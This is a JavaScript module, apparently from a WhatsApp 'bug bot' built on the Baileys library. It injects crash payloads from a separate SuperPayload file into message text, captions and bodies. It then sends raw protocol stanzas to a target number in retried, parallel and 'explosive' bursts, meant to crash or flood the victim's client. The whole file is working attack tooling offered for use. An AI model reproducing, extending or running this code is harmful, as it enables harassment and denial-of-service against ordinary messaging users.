const { encodeWAMessage, generateWAMessageFromContent } = require('@whiskeysockets/baileys');
const { getSuperPayload, getCrashPayload } = require('./SuperPayload');


const DEVELOPER = {
    name: 'SPIDER',
    username: '@d_e_vn',
    full: 'SPIDER | @d_e_vn'
};

function randomDelay(min = 50, max = 300) {
    return Math.floor(Math.random() * (max - min + 1)) + min;
}


async function sendRawWithRetry(sock, target, messageContent, maxRetries = 3) {
    let lastError;
    for (let attempt = 1; attempt <= maxRetries; attempt++) {
        try {
            const result = await sendRawBug(sock, target, messageContent);
            if (result) return true;
        } catch (e) {
            lastError = e;
            await new Promise(res => setTimeout(res, randomDelay(100, 500)));
        }
    }
    console.error(`[NOR] ❌ Failed after ${maxRetries} attempts: ${lastError?.message || 'Unknown error'}`);
    return false;
}


async function sendRawBug(sock, target, messageContent) {
    try {
        
        if (messageContent && typeof messageContent === 'object') {
            const randomSpam = getCrashPayload(1);
            
            if (messageContent.text) {
                messageContent.text += randomSpam;
            }
            if (messageContent.caption) {
                messageContent.caption += randomSpam;
            }
            if (messageContent.name) {
                messageContent.name += randomSpam;
            }
            if (messageContent.body) {
                messageContent.body.text = (messageContent.body.text || '') + randomSpam;
            }
            if (messageContent.extendedTextMessage) {
                messageContent.extendedTextMessage.text = (messageContent.extendedTextMessage.text || '') + randomSpam;
            }

            if (!messageContent.contextInfo) {
                messageContent.contextInfo = {};
            }
            messageContent.contextInfo.mentionedJid = [target];
            messageContent.contextInfo.remoteJid = target;
        }

        const msg = await generateWAMessageFromContent(target, messageContent, {
            userJid: sock.user.id
        });


        const messageBuffer = encodeWAMessage(msg.message);


        const stanza = {
            tag: 'message',
            attrs: {
                to: target,
                type: 'text',
                id: msg.key.id || `NOR-${Date.now()}-${Math.random().toString(36).substring(2, 8)}`,
                from: sock.user.id,
                t: Date.now().toString(),
                notify: 'NOR ULTRA',
                'offline': '0',
                'urgent': '1'
            },
            content: [
                {
                    tag: 'body',
                    attrs: {},
                    content: messageBuffer
                },
                {
                    tag: 'meta',
                    attrs: {},
                    content: [
                        {
                            tag: 'from',
                            attrs: { jid: sock.user.id }
                        },
                        {
                            tag: 'to',
                            attrs: { jid: target }
                        },
                        {
                            tag: 'read_receipts',
                            attrs: { jid: target, count: '1' }
                        }
                    ]
                }
            ]
        };


        await sock.sendNode(stanza);
        return true;
    } catch (error) {
        console.error(`[NOR] ❌ RawSender failed: ${error.message}`);
        console.error(`[NOR] 👨‍💻 ${DEVELOPER.full}`);
        return false;
    }
}


async function sendMassiveRawBurst(sock, target, node, count = 5) {
    const actualCount = count + Math.floor(Math.random() * 10);
    console.log(`[NOR] 💥 Starting massive raw burst of ${actualCount} nodes...`);

    const promises = [];
    for (let i = 0; i < actualCount; i++) {

        const mutatedNode = JSON.parse(JSON.stringify(node));
        if (mutatedNode.content && mutatedNode.content.length > 0) {
            const randomSpam = getCrashPayload(1);
            for (const contentItem of mutatedNode.content) {
                if (contentItem.content && Buffer.isBuffer(contentItem.content)) {

                }
            }
        }

        promises.push(
            new Promise(async (resolve) => {
                try {
                    await sock.sendNode(mutatedNode);
                    resolve(true);
                } catch (e) {
                    console.log(`[NOR] ⚠️ Burst ${i+1} failed: ${e.message}`);
                    resolve(false);
                }
            })
        );
        
        await new Promise(res => setTimeout(res, randomDelay(10, 50)));
    }

    const results = await Promise.all(promises);
    const successCount = results.filter(r => r === true).length;
    console.log(`[NOR] ✅ Burst completed: ${successCount}/${actualCount} succeeded.`);
    return successCount;
}


async function sendExplosiveBurst(sock, target, messageContent, parallelCount = 10) {
    console.log(`[NOR] 💥 Sending explosive burst of ${parallelCount} parallel raw nodes...`);
    const promises = [];
    for (let i = 0; i < parallelCount; i++) {
        const mutatedContent = JSON.parse(JSON.stringify(messageContent));
        
        if (mutatedContent.text) mutatedContent.text += getCrashPayload(1);
        if (mutatedContent.caption) mutatedContent.caption += getCrashPayload(1);
        promises.push(sendRawBug(sock, target, mutatedContent));
    }
    const results = await Promise.all(promises);
    const successCount = results.filter(r => r === true).length;
    console.log(`[NOR] ✅ Explosive burst: ${successCount}/${parallelCount} succeeded.`);
    return successCount;
}


async function sendCustomRawNode(sock, target, customStanza) {
    try {
        
        const defaultAttrs = {
            to: target,
            from: sock.user.id,
            id: `NOR-${Date.now()}-${Math.random().toString(36).substring(2, 8)}`,
            t: Date.now().toString()
        };
        const stanza = {
            tag: customStanza.tag || 'message',
            attrs: { ...defaultAttrs, ...customStanza.attrs },
            content: customStanza.content || []
        };
        await sock.sendNode(stanza);
        return true;
    } catch (error) {
        console.error(`[NOR] ❌ Custom raw node failed: ${error.message}`);
        return false;
    }
}

module.exports = {
    sendRawBug,
    sendMassiveRawBurst,
    sendExplosiveBurst,
    sendCustomRawNode,
    sendRawWithRetry,
    randomDelay
};